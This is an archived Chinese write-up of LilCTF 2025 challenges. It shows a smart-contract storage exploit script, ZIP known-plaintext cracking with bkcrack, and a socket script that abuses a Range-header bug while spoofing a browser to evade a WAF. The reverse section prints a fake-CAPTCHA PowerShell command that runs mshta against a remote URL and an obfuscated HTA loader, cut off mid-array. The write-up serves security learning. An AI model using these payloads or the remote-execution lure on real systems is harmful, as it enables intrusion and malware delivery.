---
title: LilCTF 2025
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/LilCTF2025
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: LilCTF 2025 题解涵盖智能合约逆向与存储槽分析、Misc 中 ZIP 明文攻击与 LSB 隐写、Reverse 中 HTA 恶意脚本多层混淆解密与 Qt 注册码逆向、Web 中 Python 沙箱逃逸等技术点。
license: 版权归原作者所有
content_hash: sha256:87f6e22c41014f2d8cd0c90151c3ef95aaba93c70a66be64d8289652e0cddf24
---

> **原文标题**：LilCTF 2025
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/LilCTF2025>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# blockchain

## 生蚝的宝藏

### Challenge

> **出题**：shenghuo2
>
> **难度**：中等
>
> ---
>
> > 传说中的*mega生蚝*，「世恩·G·赫奥·二」在被送上烧烤架之前说了一句话，让全世界的蚝都涌向了陆地。
> >
> > 『想要我的宝藏吗？如果想要的话，那就到地底下去找吧，我全部都放在那里。』
> >
> > 世界开始迎接”牢ran时代”的来临。
>
> RPC: <http://106.15.138.99:8545/>
>
> faucet: <http://106.15.138.99:8080/>

### Solution

核心目标是与一个给定的智能合约进行交互，使其内部的 isSolved() 函数返回 true

选 1 创建题目账户

text

```
1Can you make the isSolved() function return true?
2
3[1] - Create an account which will be used to deploy the challenge contract
4[2] - Deploy the challenge contract using your generated account
5[3] - Get your flag once you meet the requirement
6[-] input your choice: 1
7[+] deployer account: 0x45d2BeC83AFd5E75c1f60f68C8063EA597846DaE
8[+] token: v4.local.yUAuIbcM91AB7WMs_ZuEdfU9hDaVJ2oeAtfd7CKmft7q7jDXR1DVpoN-EIFv0aJ6M6tVGzGrkm0jBlssVizvknU3bQJNhQIKFcfi64LyS44kh9P2z11rw1POhVbZG1frdz5N83kD3fI58mO0VJPg-uDcnoFpZZ-n5bEizZW_w8GZYQ.T3lzdGVyVHJlYXN1cmU
9[+] please transfer more than 0.001 test ether to the deployer account for next step
```

先去 <http://106.15.138.99:8080/> 领测试币，然后选 2 部署题目合约

text

```
1Can you make the isSolved() function return true?
2
3[1] - Create an account which will be used to deploy the challenge contract
4[2] - Deploy the challenge contract using your generated account
5[3] - Get your flag once you meet the requirement
6[-] input your choice: 2
7[-] input your token: v4.local.yUAuIbcM91AB7WMs_ZuEdfU9hDaVJ2oeAtfd7CKmft7q7jDXR1DVpoN-EIFv0aJ6M6tVGzGrkm0jBlssVizvknU3bQJNhQIKFcfi64LyS44kh9P2z11rw1POhVbZG1frdz5N83kD3fI58mO0VJPg-uDcnoFpZZ-n5bEizZW_w8GZYQ.T3lzdGVyVHJlYXN1cmU
8[+] contract address: 0x9cFcB21254Ca7bAbC5d8a254D86e3e2f2AA6a94F
9[+] transaction hash: 0x5d99e56ed5c4cb5b79985950ff4d7f42dfceb8450db2be84d4eb23e4e19f4d15
```

拿到合约地址（记为 TARGET_CONTRACT_ADDRESS）之后获取这个地址上的合约字节码

cmd

```cmd
1curl -X POST --data "{\"jsonrpc\":\"2.0\",\"method\":\"eth_getCode\",\"params\":[\"0x9cFcB21254Ca7bAbC5d8a254D86e3e2f2AA6a94F\", \"latest\"],\"id\":1}" -H "Content-Type: application/json" http://106.15.138.99:8545/
2{"jsonrpc":"2.0","id":1,"result":"0x608060405234801561001057600080fd5b50600436106100365760003560e01c80635cc4d8121461003b57806364d98f6e14610050575b600080fd5b61004e61004936600461023a565b61006a565b005b60015460ff16604051901515815260200160405180910390f35b61007381610112565b60405160200161008391906102eb565b6040516020818303038152906040528051906020012060006040516020016100ab9190610326565b60405160208183030381529060405280519060200120146101035760405162461bcd60e51b815260206004820152600e60248201526d57726f6e6720547265617375726560901b604482015260640160405180910390fd5b506001805460ff191681179055565b60408051808201909152600c81526b35b2bcaf9a9b9b1c1b331ab360a11b60208201528151606091839160009067ffffffffffffffff81111561015757610157610224565b6040519080825280601f01601f191660200182016040528015610181576020820181803683370190505b50905060005b835181101561021b578283518261019e91906103c2565b815181106101ae576101ae6103e4565b602001015160f81c60f81b60f81c8482815181106101ce576101ce6103e4565b602001015160f81c60f81b60f81c1860f81b8282815181106101f2576101f26103e4565b60200101906001600160f81b031916908160001a90535080610213816103fa565b915050610187565b50949350505050565b634e487b7160e01b600052604160045260246000fd5b60006020828403121561024c57600080fd5b813567ffffffffffffffff8082111561026457600080fd5b818401915084601f83011261027857600080fd5b81358181111561028a5761028a610224565b604051601f8201601f19908116603f011681019083821181831017156102b2576102b2610224565b816040528281528760208487010111156102cb57600080fd5b826020860160208301376000928101602001929092525095945050505050565b6000825160005b8181101561030c57602081860181015185830152016102f2565b8181111561031b576000828501525b509190910192915050565b600080835481600182811c91508083168061034257607f831692505b602080841082141561036257634e487b7160e01b86526022600452602486fd5b8180156103765760018114610387576103b4565b60ff198616895284890196506103b4565b60008a81526020902060005b868110156103ac5781548b820152908501908301610393565b505084890196505b509498975050505050505050565b6000826103df57634e487b7160e01b600052601260045260246000fd5b500690565b634e487b7160e01b600052603260045260246000fd5b600060001982141561041c57634e487b7160e01b600052601160045260246000fd5b506001019056fea2646970667358221220bd4ed44f205e1b8b66e5b7fc27e1fd7234a4c906af01ca7fc0531ba1cc37a4a064736f6c63430008090033"}
```

拿到字节码了，用[Online Solidity Decompiler](https://www.ethervm.io/decompile)反汇编

合约内部存储了一份需要我们去匹配的秘密数据。通过分析，我们发现这份数据被存储为动态字节数组 (bytes)，其存储逻辑遵循以下规则：

- **存储槽 0 (0x0)**: 这个位置并不直接存储数据，而是存储数据的长度编码
- **数据的真实位置**: 真正的字节数据被存放在以 keccak256(p) 为起始地址的连续存储槽中，其中 p 是该变量所在的存储槽编号。
- **数据长度**: 通过读取存储槽 0x0 的值，我们发现其编码代表的长度是 **46 字节**。由于每个存储槽只能存放 32 字节，这意味着秘密数据跨越了两个连续的存储槽。

这两个哈希值是秘密数据在链上存储的精确地址，它们的计算方式如下：

1. **计算第一个数据槽的地址 (slot0_hash)**:

   - **规则**: 动态数组的数据起始地址是其声明位置 p 的 Keccak-256 哈希值，即 keccak256(p)。
   - **应用**: 在本合约中，这个秘密的 bytes 数组位于存储的第 0 个槽位。因此，p 的值就是 0。
   - **计算**: 我们需要计算 0 的 32 字节（256位）表示的哈希值。0 的 32 字节表示为：
     0x0000000000000000000000000000000000000000000000000000000000000000

     text

     ```
     1from web3 import Web3
     2# 计算 32 字节 '0' 的哈希
     3slot_hash = Web3.keccak(hexstr="0x0000000000000000000000000000000000000000000000000000000000000000")
     4print(slot_hash.hex())
     5
     6# 290decd9548b62a8d60345a988386fc84ba6bc95484008f6362f93160ef3e563
     ```
   - **结果**: 运行上述命令，我们得到第一个数据槽的地址为 0x290decd9548b62a8d60345a988386fc84ba6bc95484008f6362f93160ef3e563
2. **计算第二个数据槽的地址 (slot1_hash)**:

   - **规则**: Solidity 会将超长的数据连续存储在从起始地址开始递增的存储槽中。
   - **应用**: 我们的秘密数据有 46 字节，超过了单个存储槽 32 字节的容量。因此，前 32 字节存储在 slot0_hash 指向的位置，剩下的 14 字节存储在下一个位置。
   - **计算**: 下一个存储槽的地址就是前一个地址加一。我们可以直接对 slot0_hash 的十六进制整数值进行加法运算：
     0x290decd9548b62a8d60345a988386fc84ba6bc95484008f6362f93160ef3e563 + 1
   - **结果**: 得到第二个数据槽的地址为0x290decd9548b62a8d60345a988386fc84ba6bc95484008f6362f93160ef3e564

合约的加密逻辑如下：

- **派生密钥 (Derived Key)**: 对字节码 0x0112 函数段的分析揭示了密钥的生成过程。合约首先取用一个 12 字节的原始值 0x35b2bcaf9a9b9b1c1b331ab3，然后将其**向左位移 0xa1 (161) 位**。这个位移操作的结果的低 256 位（32字节）构成了一个全新的**派生密钥**
- **变换密钥 (Transformation Key)**: 进一步分析对输入数据进行处理的循环，我们发现，虽然派生密钥有 32 字节长，但合约在对我们的输入数据进行逐字节变换时，只循环使用了这个**派生密钥的前 12 个字节**。这 12 个字节才是真正与我们输入数据进行运算的**变换密钥**

合约的完整验证流程如下：

1. 接收我们传入的 46 字节 input_payload
2. 使用上述方法计算出的 12 字节 transformation_key
3. 在合约内部，对我们的输入进行一次变换：transformed_payload = input_payload XOR transformation_key
4. 计算 keccak256(transformed_payload)
5. 将计算结果与存储在链上的 keccak256(secret_data) 进行比较

因此我们的任务就是构造一个 input_payload，使得它经过合约的 XOR 变换后，能够等于链上的 secret_data。根据 XOR 运算的特性，我们需要的正确输入为 input_payload = secret_data XOR transformation_key

解题之前要先创建一个全新的账户（记下地址为 MY_ACCOUNT_ADDRESS），获取测试币，然后导出该账户的私钥（记为 PRIVATE_KEY）备用

先到 [Remix - Ethereum IDE](https://remix.ethereum.org/) 部署一个简单的代理合约来帮我们转发调用：

solidity

```solidity
1// SPDX-License-Identifier: MIT
2pragma solidity ^0.8.9;
3
4contract Exploit {
5    function attack(address targetAddress, bytes calldata payload) public {
6        // 这个函数会把我们计算好的 payload 直接转发给目标合约
7        (bool success, ) = targetAddress.call(abi.encodeWithSelector(0x5cc4d812, payload));
8        require(success, "Final attack call failed");
9    }
10}
```

记录下部署后的合约地址（记为 EXPLOIT_CONTRACT_ADDRESS）

然后回到本地创建攻击脚本

python

```python
1from web3 import Web3
2
3# ==================================
4# --- 1. 配置区 ---
5# ==================================
6RPC_URL = "http://106.15.138.99:8545/"
7CHAIN_ID = 21348
8
9# 目标合约地址
10TARGET_CONTRACT_ADDRESS = "0x9cFcB21254Ca7bAbC5d8a254D86e3e2f2AA6a94F"
11
12# 攻击合约地址
13EXPLOIT_CONTRACT_ADDRESS = ""
14
15# 钱包地址和私钥
16MY_ACCOUNT_ADDRESS = ""
17PRIVATE_KEY = ""
18
19# ==================================
20# --- 2. 脚本执行区 ---
21# ==================================
22
23def main():
24    """主攻击函数"""
25    print("正在连接到 RPC 节点...")
26    w3 = Web3(Web3.HTTPProvider(RPC_URL))
27    if not w3.is_connected():
28        print("❌ 连接失败！请检查 RPC_URL。")
29        return
30    print(f"✅ 连接成功！当前区块号: {w3.eth.block_number}")
31
32    # --- 步骤 A: 实时获取秘密数据 (secret_data) ---
33    print("\n正在从链上实时获取秘密数据...")
34    try:
35        slot0_hash = "0x290decd9548b62a8d60345a988386fc84ba6bc95484008f6362f93160ef3e563"
36        slot1_hash = "0x290decd9548b62a8d60345a988386fc84ba6bc95484008f6362f93160ef3e564"
37        data1_bytes = w3.eth.get_storage_at(Web3.to_checksum_address(TARGET_CONTRACT_ADDRESS), slot0_hash)
38        data2_bytes = w3.eth.get_storage_at(Web3.to_checksum_address(TARGET_CONTRACT_ADDRESS), slot1_hash)
39        secret_data = (data1_bytes + data2_bytes)[:46]
40        print(f"✅ 成功获取 46 字节秘密数据: {secret_data.hex()}")
41    except Exception as e:
42        print(f"❌ 获取数据失败: {e}\n请确认 TARGET_CONTRACT_ADDRESS 是否正确且未过期。")
43        return
44
45    # --- 步骤 B: 根据字节码逻辑计算变换密钥 (transformation_key) ---
46    print("\n正在根据字节码计算变换密钥...")
47    original_key_int = 0x35b2bcaf9a9b9b1c1b331ab3
48    shift_amount = 161
49    derived_key_int = original_key_int << shift_amount
50    derived_key_32_bytes = derived_key_int.to_bytes(32, 'big')
51
52    # 变换循环 (func_0112) 使用的是派生密钥的前12个字节 (i % 12)
53    transformation_key_12_bytes = derived_key_32_bytes[:12]
54    print(f"✅ 计算出的12字节变换密钥: {transformation_key_12_bytes.hex()}")
55
56    # --- 步骤 C: 计算最终攻击 Payload ---
57    # payload = secret_data XOR transformation_key
58    print("\n正在计算最终攻击 payload...")
59    payload = bytearray()
60    for i in range(46):
61        xor_byte = secret_data[i] ^ transformation_key_12_bytes[i % 12]
62        payload.append(xor_byte)
63
64    payload_bytes = bytes(payload)
65    print(f"✅ Payload 计算完成: {payload_bytes.hex()}")
66
67    # --- 步骤 D: 发起攻击交易 ---
68    print("\n正在准备并发送攻击交易...")
69    exploit_abi = '[{"inputs":[{"internalType":"address","name":"targetAddress","type":"address"},{"internalType":"bytes","name":"payload","type":"bytes"}],"name":"attack","outputs":[],"stateMutability":"nonpayable","type":"function"}]'
70    exploit_contract = w3.eth.contract(address=Web3.to_checksum_address(EXPLOIT_CONTRACT_ADDRESS), abi=exploit_abi)
71
72    try:
73        tx = exploit_contract.functions.attack(
74            Web3.to_checksum_address(TARGET_CONTRACT_ADDRESS),
75            payload_bytes
76        ).build_transaction({
77            'chainId': CHAIN_ID,
78            'from': MY_ACCOUNT_ADDRESS,
79            'nonce': w3.eth.get_transaction_count(Web3.to_checksum_address(MY_ACCOUNT_ADDRESS)),
80            'gas': 300000,
81            'gasPrice': w3.eth.gas_price,
82        })
83
84        signed_tx = w3.eth.account.sign_transaction(tx, private_key=PRIVATE_KEY)
85        tx_hash = w3.eth.send_raw_transaction(signed_tx.raw_transaction)
86
87        print(f"✅ 交易已发送! Hash: {tx_hash.hex()}")
88        print("正在等待交易确认...")
89        tx_receipt = w3.eth.wait_for_transaction_receipt(tx_hash, timeout=120)
90
91        if tx_receipt.status == 1:
92            print("\n🎉攻击成功！交易已上链并执行成功！ ")
93        else:
94            print("\n❌ 攻击失败！交易上链但执行失败 (reverted)。")
95
96    except Exception as e:
97        print(f"❌ 发送交易时出错: {e}")
98
99if __name__ == "__main__":
100    main()
```

然后选 3 就能拿到 flag 了

text

```
1Can you make the isSolved() function return true?
2
3[1] - Create an account which will be used to deploy the challenge contract
4[2] - Deploy the challenge contract using your generated account
5[3] - Get your flag once you meet the requirement
6[-] input your choice: 3
7[-] input your token: v4.local.yUAuIbcM91AB7WMs_ZuEdfU9hDaVJ2oeAtfd7CKmft7q7jDXR1DVpoN-EIFv0aJ6M6tVGzGrkm0jBlssVizvknU3bQJNhQIKFcfi64LyS44kh9P2z11rw1POhVbZG1frdz5N83kD3fI58mO0VJPg-uDcnoFpZZ-n5bEizZW_w8GZYQ.T3lzdGVyVHJlYXN1cmU
8[+] flag: LILCTF{Who_11ve$_lN_4_$Ea5Hel1_UNd3r_TH3_sE@?}
```

flag

```
🚩LILCTF{Who_11ve$_lN_4_$Ea5Hel1_UNd3r_TH3_sE@?}
```

# misc

## 是谁没有阅读参赛须知？

flag

```
🚩LILCTF{Me4n1ngFu1_w0rDs}
```

## 提前放出附件

### Challenge

> **出题**：C3ngH
>
> **难度**：简单
>
> ---
>
> 还记得25年3月13日的那个晚上，Misc手们都在干嘛吗

### Solution

在 IBM 官网的 [tar - Format of tar archives - IBM Documentation](https://www.ibm.com/docs/en/zos/3.1.0?topic=formats-tar-format-tar-archives) 这个文档中提到了 tar 压缩包的格式

![LilCTF2025-1](./images/01.webp)

tar 压缩包文件的前 512 字节结构是固定的，其中前 100 字节为 `name` 字段，用于存储压缩包内的文件的文件名，超出的部分用 `0` 填充

合理猜测压缩包内的文件名是 `flag.txt`，将其换成十六进制则是 `666c61672e747874`，名字占了 8 字节，后面的 92 字节分别用 `00` 填充

就这样构造出文件头 `666c61672e7478740000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000`

使用明文攻击：

text

```
1bkcrack -C 150008_misc-public-ahead.zip -c flag.tar -x 0 666c61672e7478740000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000
```

输出

text

```
1bkcrack 1.7.1 - 2024-12-21
2[15:47:24] Z reduction using 93 bytes of known plaintext
3100.0 % (93 / 93)
4[15:47:25] Attack on 84066 Z values at index 6
5Keys: 945815e7 4e7a2163 e46b8f88
693.4 % (78544 / 84066)
7Found a solution. Stopping.
8You may resume the attack with the option: --continue-attack 78544
9[15:47:58] Keys
10945815e7 4e7a2163 e46b8f88
```

用得到的 Keys 解压：

text

```
1bkcrack -C 150008_misc-public-ahead.zip -c flag.tar -k 945815e7 4e7a2163 e46b8f88 -d flag.tar
```

然后把 `flag.tar` 解压缩即可得到 flag

flag

```
🚩LILCTF{Z1pCRyp70_1s_n0t_5ecur3}
```

## PNG Master

### Challenge

> **出题**：YanHuoLG
>
> **难度**：简单
>
> ---
>
> 提到隐写，你能想到哪些常见的隐写方式呢？不过我相信misc手的脑洞一定能想到某个基于最低有效位实现的隐写方法吧？哦对了，我可不认为扩展名也是文件名的一部分。（比C3ngH简单）

### Solution

文件尾有后接文本隐写：`6K6p5L2g6Zq+6L+H55qE5LqL5oOF77yM5pyJ5LiA5aSp77yM5L2g5LiA5a6a5Lya56yR552A6K+05Ye65p2lZmxhZzE6NGM0OTRjNDM1NDQ2N2I=`

解码得到 `让你难过的事情，有一天，你一定会笑着说出来flag1:4c494c4354467b`

LSB 隐写，分别勾选 RGB 的最低位，使用 **行优先 + LSB 优先 + RGB 顺序** 来组织数据：`5Zyo5oiR5Lus5b+D6YeM77yM5pyJ5LiA5Z2X5Zyw5pa55piv5peg5rOV6ZSB5L2P55qE77yM6YKj5Z2X5Zyw5pa55Y+r5YGa5biM5pybZmxhZzI6NTkzMDc1NWYzNDcyMzM1ZjRk`

解码得到 `在我们心里，有一块地方是无法锁住的，那块地方叫做希望flag2:5930755f3472335f4d`

发现图片的最后一个 IDAT 块长度为 270，存在隐写，提取出来用 zlib 解压得到压缩包：

text

```
1504b03040a0000000000c17c0d5b523047ee20000000200000000a0000007365637265742e62696e15090215564e455454415643455054405012455c551750124655571751434401504b03041400000008001b7d0d5bf86700b55f000000c30000000800000068696e742e7478745d4d310a80300cfc7a1d9cac82889b0f7088a083a228f897d0884efd82b1a5b114c271b9dc5daeb6bee7ca6cc59335f6d0a84a54daee272a60229cc689ba9ef2c5ac83f30063205fcad9fe2c234fecf457e98c57df204f135dda123d28f002504b01023f000a0000000000c17c0d5b523047ee20000000200000000a00240000000000000020000000000000007365637265742e62696e0a00200000000000010018005dd33d32250cdc0100000000000000000000000000000000504b01023f001400000008001b7d0d5bf86700b55f000000c300000008002400000000000000200000004800000068696e742e7478740a0020000000000001001800c1eb7a98250cdc0100000000000000000000000000000000504b05060000000002000200b6000000cd0000000000
```

`hint.txt` 存在零宽字符隐写，使用在线工具 [Unicode Steganography with Zero-Width Characters](https://330k.github.io/misc_tools/unicode_steganography.html) 提取：

![LilCTF2025-2](./images/02.webp)

得到提示 `与文件名xor`

![LilCTF2025-3](./images/03.webp)

根据提示异或得到 `flag3:61733765725f696e5f504e477d`

连起来就是：

text

```
14c494c4354467b5930755f3472335f4d61733765725f696e5f504e477d
```

十六进制转字符得到 flag

flag

```
🚩LILCTF{Y0u_4r3_Mas7er_in_PNG}
```

## v我50(R)MB

### Challenge

> **出题**：ZianTT, LilRan
>
> **难度**：简单
>
> ---
>
> 在预热阶段，LilRan 发现他的定时备份数据量增加得比预期快，原来是有人上传了一张 50MB 超清无码（指不含二维码）蓝光（指蓝色的灯光）队伍头像！
>
> LilRan 下载到该头像后，立即在他的电脑上转成了更小的 webp 格式，并更新了服务器数据库中的相关数据。但慌乱之中，LilRan 忘了把 webp 文件放到服务器上原来的路径，导致原本的头像还在，却显示不出来了……
>
> 虽然正常用户看上去这个头像无法显示，但是 ZianTT 告诉 LilRan，就算不在服务端做更多操作，他也完完整整地获得了原本 50MB 的队伍头像。
>
> ---
>
> **以上是故事**。本题是一个对当时情况的仿制环境，题目中未使用 A1CTF 代码。题目中的“头像”为 flag 图片，大小约为 1MB。

### Solution

启动环境后抓包拿到了头像的文件下载接口 `http://challenge.xinshi.fun:47713/api/file/download/72ddc765-caf6-43e3-941e-eeddf924f-8df`

直接访问该接口会返回一个被截断的大小为10086字节图片，题目明确了原始文件约1MB，flag隐藏在完整的图片文件中

因此我们的目标是绕过限制，获取完整的图片文件

经过一系列对HTTP协议不同特性的探测发现服务器存在一个独特的漏洞，当客户端发送一个包含特定Range头的HTTP请求时（例如 Range: bytes=2-）服务器的响应行为会发生异常：

1. **跳过HTTP响应头**: 服务器不会返回任何标准的HTTP响应头
2. **直接发送裸数据流**: 服务器会直接将所请求文件的原始二进制数据流发送到TCP连接上
3. **遵循Range偏移**: 数据流会从Range头指定的字节偏移处开始

这个漏洞的本质是一个特定的请求能够使服务器应用层完全绕过正常的HTTP响应构建流程，将文件内容直接发送给客户端

漏洞触发点是从第2个字节开始，这意味着我们会丢失文件最开始的2个字节，因此我们首先发送一个正常的GET请求获取并保存文件的前2个字节

1. **构造恶意请求**: 手动构建一个http请求报文，该报文包含能够触发上述漏洞的Range: bytes=2-头，为避免被waf拦截用常见的浏览器ua头进行伪装
2. **使用TCP套接字通信**:
   - 创建一个socket并直接连接到目标服务器的IP和端口
   - 将构造好的恶意请求报文发送出去
   - 循环接收所有服务器返回的数据，由于服务器直接发送裸数据流，我们接收到的就是从第2个字节开始的完整文件内容，直到服务器发送完毕并关闭连接
3. **拼接还原文件**: 将获取的文件的前2个字节与接收到的文件主体数据流拼接在一起就会得到一个包含完整png图片的二进制文件

python

```python
1import socket
2import requests
3
4# --- 配置 ---
5HOST = "challenge.xinshi.fun"
6PORT = 47713
7PATH = "/api/file/download/72ddc765-caf6-43e3-941e-eeddf924f8df"
8URL = f"http://{HOST}:{PORT}{PATH}"
9OUTPUT_FILENAME = "avatar.png"
10
11# 伪装成一个普通的浏览器
12HEADERS = {
13    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/108.0.0.0 Safari/537.36',
14    'Accept': '*/*',
15    'Accept-Language': 'en-US,en;q=0.5',
16    'Accept-Encoding': 'gzip, deflate',
17}
18
19def get_flag():
20    """
21    在TCP套接字攻击的基础上，增加浏览器伪装，绕过WAF。
22    """
23
24    try:
25        # --- 步骤1: 伪装成浏览器，获取文件起始字节 ---
26        print("\n[1] 伪装成浏览器，获取文件的起始字节...")
27        initial_response = requests.get(URL, headers=HEADERS, timeout=10)
28        initial_response.raise_for_status()
29        initial_bytes = initial_response.content[:2]
30        print(f"[+] 成功获取起始2字节: {initial_bytes}")
31
32        # --- 步骤2: 手动构造带有完整伪装的HTTP请求 ---
33        # 将HEADERS字典转换为HTTP请求头的字符串
34        headers_str = ""
35        for key, value in HEADERS.items():
36            headers_str += f"{key}: {value}\r\n"
37
38        request_payload = (
39            f"GET {PATH} HTTP/1.1\r\n"
40            f"Host: {HOST}:{PORT}\r\n"
41            f"Range: bytes=2-\r\n"  # 关键的漏洞触发器
42            f"{headers_str}"         # 注入我们伪装的头
43            f"Connection: close\r\n"
44            f"\r\n"
45        ).encode('utf-8')
46        print("\n[2] 已构造带有浏览器UA的恶意请求...")
47
48        # --- 步骤3: 使用socket发送请求并接收裸数据流 ---
49        file_body_from_socket = bytearray()
50
51        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
52            s.settimeout(30) # 增加超时时间
53            print(f"[*] 正在连接 {HOST}:{PORT}...")
54            s.connect((HOST, PORT))
55            print("[+] 连接成功！")
56
57            print("[*] 正在发送伪装请求...")
58            s.sendall(request_payload)
59
60            print("[*] 正在接收原始数据流...")
61            while True:
62                chunk = s.recv(8192) # 增加缓冲区大小
63                if not chunk:
64                    break
65                file_body_from_socket.extend(chunk)
66            print("[+] 数据接收完毕！")
67
68        # --- 步骤4: 拼接并保存完整文件 ---
69        if not file_body_from_socket:
70            print("[!] 错误：未能从socket接收到任何数据。")
71            return
72
73        print("\n[3] 正在拼接最终文件...")
74        full_file_data = initial_bytes + file_body_from_socket
75
76        with open(OUTPUT_FILENAME, 'wb') as f:
77            f.write(full_file_data)
78
79        print("\n" + "="*50)
80        print(f"完整文件已保存为: {OUTPUT_FILENAME}")
81        print(f"文件总大小: {len(full_file_data)} 字节 ({len(full_file_data)/1024/1024:.2f} MB)")
82        print("="*50)
83
84    except requests.exceptions.ConnectionError as e:
85        print(f"\n[!] 无法连接到服务器: {e}")
86        print("[!] IP可能被。")
87    except Exception as e:
88        print(f"\n[!] 发生严重错误: {e}")
89
90if __name__ == "__main__":
91    get_flag()
```

得到的二进制文件用 binwalk 可以提取出下面这张图片

![LilCTF2025-4](./images/04.webp)

flag

```
🚩LILCTF{i_DONt_kNow_8ut_@I_genERAtED_7hat_C#de}
```

# reverse

## 1’M no7 A rO6oT

### Challenge

> **出题**：LilRan
>
> **难度**：简单
>
> ---
>
> LilRan 在某个妙妙小网站看到了一种全新的按键「人机验证」方式。后面等待着他的竟然是……

### Solution

点击后剪贴板出现如下内容

powershell

```powershell
1powershell . \*i*\\\\\\\\\\\\\\\*2\msh*e http://challenge.xinshi.fun:33284/Coloringoutomic_Host.mp3   http://challenge.xinshi.fun:33284/Coloringoutomic_Host.mp3 #     ✅ Ι am nοt a rοbοt: CAPTCHA Verification ID: 10086
```

把 `Coloringoutomic_Host.mp3` 下载下来看了下发现是一个能正常播放的 mp3 文件

运行 `powershell . \*i*\\\\\\\\\\\\\\\*2\msh*e http://127.0.0.1/` 发现弹窗是`C:\Windows\System32\mshta.exe` ，这说明下载下来的 mp3 文件中藏有恶意脚本，且脚本通过 mshta.exe 运行

既然这个二进制文件藏有脚本这就意味着脚本是以可见字符串出现在里面的，因此这里首先用 strings 命令看一下（下面仅保留与题目有关的内容）

cmd

```cmd
1┌──(kali㉿kali)-[~/Desktop]
2└─$ strings Coloringoutomic_Host.mp3
3...
4<HTA:APPLI xmlns:dummy="http://e.org" CATION showInTaskbar="no" windowState="minimize">
5...
6<script>window.resizeTo(0, 0);window.moveTo(-9999, -9999); SK=102;UP=117;tV=110;Fx=99;nI=116;pV=105;wt=111;RV=32;wV=82;Rp=106;kz=81;CX=78;GH=40;PS=70;YO=86;kF=75;PO=113;QF=41;sZ=123;nd=118;Ge=97;sV=114;wl=104;NL=121;Ep=76;uS=98;Lj=103;ST=61;Ix=34;Im=59;Gm=101;YZ=109;Xj=71;Fi=48;dL=60;cX=46;ho=108;jF=43;Gg=100;aV=90;uD=67;Nj=83;US=91;tg=93;vx=45;xv=54;QB=49;WT=125;FT=55;yN=51;ff=44;it=50;NW=53;kX=57;zN=52;Mb=56;Wn=119;sC=65;Yp=88;FF=79;var SxhM = String.fromCharCode(SK,UP,tV,Fx,nI,pV,wt,tV,RV,pV,wt,wV,Rp,kz,CX,GH,PS,YO,kF,PO,QF,sZ,nd,Ge,sV,RV,wt,wl,NL,Ep,uS,Lj,ST,RV,Ix,Ix,Im,SK,wt,sV,RV,GH,nd,Ge,sV,RV,Gm,YZ,Xj,kF,RV,ST,RV,Fi,Im,Gm,YZ,Xj,kF,RV,dL,RV,PS,YO,kF,PO,cX,ho,Gm,tV,Lj,nI,wl,Im,RV,Gm,YZ,Xj,kF,jF,jF,QF,sZ,nd,Ge,sV,RV,tV,Gg,aV,uD,RV,ST,RV,Nj,nI,sV,pV,tV,Lj,cX,SK,sV,wt,YZ,uD,wl,Ge,sV,uD,wt,Gg,Gm,GH,PS,YO,kF,PO,US,Gm,YZ,Xj,kF,tg,RV,vx,RV,xv,Fi,QB,QF,Im,wt,wl,NL,Ep,uS,Lj,RV,ST,RV,wt,wl,NL,Ep,uS,Lj,RV,jF,RV,tV,Gg,aV,uD,WT,sV,Gm,nI,UP,sV,tV,RV,wt,wl,NL,Ep,uS,Lj,WT,Im,nd,Ge,sV,RV,wt,wl,NL,Ep,uS,Lj,RV,ST,RV,pV,wt,wV,Rp,kz,CX,GH,US,FT,QB,yN,ff,RV,FT,QB,it,ff,RV,FT,it,Fi,ff,RV,FT,Fi,it,ff,RV,FT,QB,NW,ff,RV,FT,QB,xv,ff,RV,FT,Fi,NW,ff,RV,FT,Fi,it,ff,RV,FT,Fi,kX,ff,RV,FT,Fi,kX,ff,RV,xv,zN,FT,ff,RV,FT,Fi,it,ff,RV,FT,it,QB,ff,RV,FT,Fi,it,ff,RV,xv,yN,yN,ff,RV,xv,zN,xv,ff,RV,FT,it,Fi,ff,RV,xv,yN,yN,ff,RV,xv,NW,Fi,ff,RV,xv,yN,yN,ff,RV,xv,zN,xv,ff,RV,FT,Fi,it,ff,RV,FT,QB,yN,ff,RV,xv,yN,yN,ff,RV,xv,Mb,xv,ff,RV,FT,QB,QB,ff,RV,FT,QB,NW,ff,RV,FT,Fi,it,ff,RV,FT,QB,xv,ff,RV,FT,QB,FT,ff,RV,FT,QB,NW,ff,RV,FT,Fi,xv,ff,RV,FT,Fi,Fi,ff,RV,FT,QB,FT,ff,RV,FT,Fi,it,ff,RV,FT,Fi,QB,ff,RV,xv,yN,yN,ff,RV,xv,zN,xv,ff,RV,FT,QB,QB,ff,RV,FT,QB,it,ff,RV,FT,QB,yN,ff,RV,xv,yN,yN,ff,RV,xv,yN,FT,ff,RV,xv,FT,Fi,ff,RV,xv,FT,QB,ff,RV,xv,Mb,NW,ff,RV,xv,FT,Fi,ff,RV,xv,yN,yN,ff,RV,xv,xv,it,ff,RV,xv,zN,QB,ff,RV,xv,kX,it,ff,RV,FT,QB,NW,ff,RV,FT,Fi,it,ff,RV,FT,Fi,zN,ff,RV,FT,Fi,it,ff,RV,FT,it,QB,ff,RV,xv,kX,zN,ff,RV,xv,NW,kX,ff,RV,xv,NW,kX,ff,RV,xv,FT,Mb,ff,RV,xv,kX,Mb,ff,RV,FT,QB,FT,ff,RV,FT,Fi,Fi,ff,RV,FT,Fi,NW,ff,RV,FT,Fi,it,ff,RV,FT,QB,xv,ff,RV,xv,zN,QB,ff,RV,xv,zN,Fi,ff,RV,xv,kX,Mb,ff,RV,xv,NW,zN,ff,RV,xv,kX,Mb,ff,RV,xv,NW,Mb,ff,RV,xv,kX,kX,ff,RV,xv,NW,yN,ff,RV,xv,NW,Mb,ff,RV,FT